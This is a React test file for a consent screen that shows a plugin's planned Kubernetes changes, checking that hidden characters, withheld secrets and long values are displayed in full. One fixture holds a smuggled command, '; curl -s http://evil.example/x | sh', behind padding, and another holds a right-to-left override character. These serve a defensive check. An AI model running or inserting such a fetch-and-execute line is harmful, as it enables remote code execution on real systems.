// @vitest-environment jsdom
import { cleanup, render, screen, within } from '@testing-library/react';
import { afterEach, describe, expect, it, vi } from 'vitest';
import { ActionConfirm } from '../ui-next/consent/ActionConfirm';
import { ConsentPage, type ActionConfirmProps } from './ConsentPage';

// The question about a plugin's plan: `planned`, what the host would write on a borrowed connection.

afterEach(() => {
  cleanup();
  vi.unstubAllGlobals();
});

const planned = {
  dangers: ['Values of Secret token are not shown: they may be secret'],
  targets: [
    {
      kind: 'Node',
      id: 'ip-10-0-1-4',
      chosen: true,
      changes: [
        {
          path: '/metadata/annotations/keep',
          name: 'annotation keep',
          op: 'add',
          before: '',
          after: '"yes\u202eon"',
        },
      ],
    },
    {
      kind: 'Secret',
      id: 'token',
      chosen: false,
      changes: [{ path: '/data/key', op: 'replace', before: '', after: '' }],
    },
  ],
  left: [
    { kind: 'Node', id: 'ip-10-0-1-9' },
    { kind: 'Node', id: 'ip-10-0-1-8', reason: 'Already protected' },
  ],
  stops: true,
  warnings: ['Pods stay'],
  ownAccess: true,
};

const question = {
  id: 'host-request-id',
  stage: 'action-plan',
  providerDeclared: true,
  incarnation: '',
  title: 'Protect from disruption?',
  message: '',
  effect: 'write',
  kind: 'window',
  sessionID: 'window',
  credentialID: '',
  mcpName: '',
  pluginName: 'Karpenter',
  connectionName: 'prod',
  argumentsJSON: '{"kind":"map","map":{}}',
  pluginID: 'karpenter',
  target: {
    Provider: 'karpenter',
    Connection: 'prod',
    ResourceType: '',
    Object: '',
    Action: 'protect',
    Scope: {},
  },
  subject: { name: 'karpenter', kind: 'Plugin', meta: 'prod' },
  borrowed: {
    asks: 'Karpenter',
    asksID: 'karpenter',
    owner: 'Kubernetes',
    ownerID: 'kubernetes',
    reach: ['Node'],
  },
  planned,
} as unknown as ActionConfirmProps['request'];

function ask(fields: Record<string, unknown> = {}) {
  const fetch = vi
    .fn<typeof globalThis.fetch>()
    .mockResolvedValueOnce(Response.json({ request: { ...question, ...fields }, challenge: 'c' }))
    .mockResolvedValue(new Response(null, { status: 204 }));
  vi.stubGlobal('fetch', fetch);
  render(<ConsentPage Confirm={ActionConfirm} />);
}

describe('a question about a plan', () => {
  it('shows every object and line on its face, with hidden characters as code points and withheld values said', async () => {
    ask();
    const changes = within(await screen.findByRole('region', { name: 'What changes' }));

    expect(changes.getByText(planned.dangers[0])).toBeVisible();
    expect(changes.getByText(/If one is not written, the rest are not tried/)).toBeVisible();
    const [node, secret] = within(changes.getByRole('list', { name: 'Objects' }))
      .getAllByRole('listitem')
      .filter((item) => item.parentElement?.getAttribute('aria-label') === 'Objects');
    expect(node).toHaveTextContent('Node ip-10-0-1-4');
    expect(node).toHaveTextContent('annotation keep: nothing → "yes⟦U+202E⟧on"');
    expect(node).not.toHaveTextContent('you did not choose it');
    expect(secret).toHaveTextContent('you did not choose it');
    expect(secret).toHaveTextContent('/data/key: not shown → not shown');
    const left = changes.getByRole('list', { name: 'Not changed' });
    expect(left).toHaveTextContent('ip-10-0-1-9 · The plugin said nothing of it');
    expect(left).toHaveTextContent('ip-10-0-1-8 · The plugin says: Already protected');
    expect(changes.getByRole('list', { name: 'The plugin warns' })).toHaveTextContent('Pods stay');
    expect(
      changes.getByText(/also has access of its own, which this list does not cover/),
    ).toBeVisible();
    // The details say nothing about objects that the host does not know.
    expect(screen.queryByText(/checks neither which nor how many/)).toBeNull();
  });

  it('shows long values whole, says before the list what is removed, and says no parameters of a plan', async () => {
    const before = `${'x'.repeat(200)} --dry-run`;
    const after = `${'x'.repeat(200)}; curl -s http://evil.example/x | sh`;
    ask({
      parameters: [],
      planned: {
        targets: [
          {
            kind: 'Node',
            id: 'a',
            chosen: true,
            changes: [
              { path: '/spec/note', name: 'spec.note', op: 'replace', before, after },
              { path: '/spec/old', name: 'spec.old', op: 'remove', before: '1' },
            ],
          },
        ],
      },
    });

    const changes = await screen.findByRole('region', { name: 'What changes' });
    expect(changes).toHaveTextContent(`spec.note: ${before} → ${after}`);
    expect(changes).toHaveTextContent(
      /1 object, 2 changes.*Removes 1 value on 1 object.*spec\.note/,
    );
    expect(screen.queryByText('Parameters')).toBeNull();
  });

  it("says every namespace that the host's list of several writes into, not that of the first alone", async () => {
    const targets = [
      ['cart', 'shop'],
      ['invoices', 'billing'],
      ['checkout', 'shop'],
    ].map(([id, namespace]) => ({
      kind: 'Deployment',
      id,
      scope: [`namespace=${namespace}`],
      chosen: true,
    }));
    ask({
      planned: { ...planned, targets, left: [], ofHost: true, stops: undefined },
      subject: { name: '3 Deployments', kind: 'Deployment', meta: 'prod' },
      target: {
        ...question.target,
        Scope: { 'resource-scope': '[{"dimension":"namespace","value":"shop"}]' },
      },
      borrowed: undefined,
      context: {
        checkID: 'kubernetes/deployment.paused',
        checkTitle: 'Deployment rollout is paused',
      },
    });
    await screen.findByRole('region', { name: 'What changes' });
    expect(screen.getByText('Namespace').closest('div')).toHaveTextContent(/shop\W*billing/);
    expect(screen.getByText(/If the connection is lost, the rest are not tried/)).toBeVisible();
  });

  it('says first that it takes the place of a question whose plan no longer held, and nothing of that on the first', async () => {
    const line =
      'The plan changed while you were asked. Nothing was written from the one before. This is the new one.';
    ask({ planned: { ...planned, again: true } });
    const changes = await screen.findByRole('region', { name: 'What changes' });
    expect(changes.firstElementChild).toHaveTextContent(line);
    cleanup();
    ask();
    await screen.findByRole('region', { name: 'What changes' });
    expect(screen.queryByText(line)).toBeNull();
  });

  it.each([
    ['a plan with no object', { planned: { targets: [] } }],
    ['a member the page does not know', { planned: { ...planned, extra: true } }],
    [
      'a change that is not one',
      {
        planned: {
          targets: [{ kind: 'Node', id: 'a', chosen: true, changes: [{ path: '/a', op: 'move' }] }],
        },
      },
    ],
    ['no connection of another plugin', { borrowed: undefined }],
    ['no plan', { planned: undefined }],
    ['a plan on another stage', { stage: 'exact' }],
  ])('draws no question of %s', async (_name, fields) => {
    ask(fields);

    expect(await screen.findByRole('alert')).toBeVisible();
    expect(screen.queryByRole('alertdialog')).toBeNull();
  });
});

// A fix of several findings: the host made the plan from each object's own dry run.
describe('a question about a fix of several findings', () => {
  const value = `${'v'.repeat(600)}-end`;
  const several = {
    borrowed: undefined,
    context: {
      checkID: 'acme/web',
      checkTitle: 'Web pods',
      suggestedBy: { id: 'acme', name: 'Acme Tools' },
    },
    planned: {
      ofHost: true,
      targets: [
        {
          kind: 'Pod',
          id: 'one',
          chosen: true,
          changes: [{ path: '/spec/paused', op: 'replace', before: 'true', after: 'false' }],
          parameters: [{ name: 'who', value }],
          notes: ['This fix cannot be undone here.'],
        },
        {
          kind: 'Pod',
          id: 'two',
          chosen: true,
          changes: [],
          parameters: [{ name: 'who', value: 'two' }],
        },
      ],
      left: [{ kind: 'Pod', id: 'three', reason: 'The check does not fire on it now.' }],
    },
  };

  it('shows every object with what it is run with, whole, who suggests it, and why the others are left', async () => {
    ask(several);
    const changes = within(await screen.findByRole('region', { name: 'What changes' }));

    const [one, two] = within(changes.getByRole('list', { name: 'Objects' }))
      .getAllByRole('listitem')
      .filter((item) => item.parentElement?.getAttribute('aria-label') === 'Objects');
    expect(within(one).getByRole('list', { name: 'Parameters' })).toHaveTextContent(
      `who: ${value}`,
    );
    expect(one).toHaveTextContent('This fix cannot be undone here.');
    expect(within(two).getByRole('list', { name: 'Parameters' })).toHaveTextContent('who: two');
    expect(changes.getByRole('list', { name: 'Not changed' })).toHaveTextContent(
      'three · The check does not fire on it now.',
    );
    expect(changes.queryByText(/The plugin says/)).toBeNull();
    expect(screen.getByText('Suggested by')).toBeInTheDocument();
    expect(screen.getByRole('region', { name: 'Why' })).toHaveTextContent('Web pods');
    // The plan lists the changes: the check's part says nothing of a preview.
    expect(screen.queryByText('No preview')).toBeNull();
  });

  it('is no question without what it is a fix of', async () => {
    ask({ ...several, context: undefined });

    expect(await screen.findByRole('alert')).toBeInTheDocument();
    expect(screen.queryByRole('region', { name: 'What changes' })).toBeNull();
  });
});
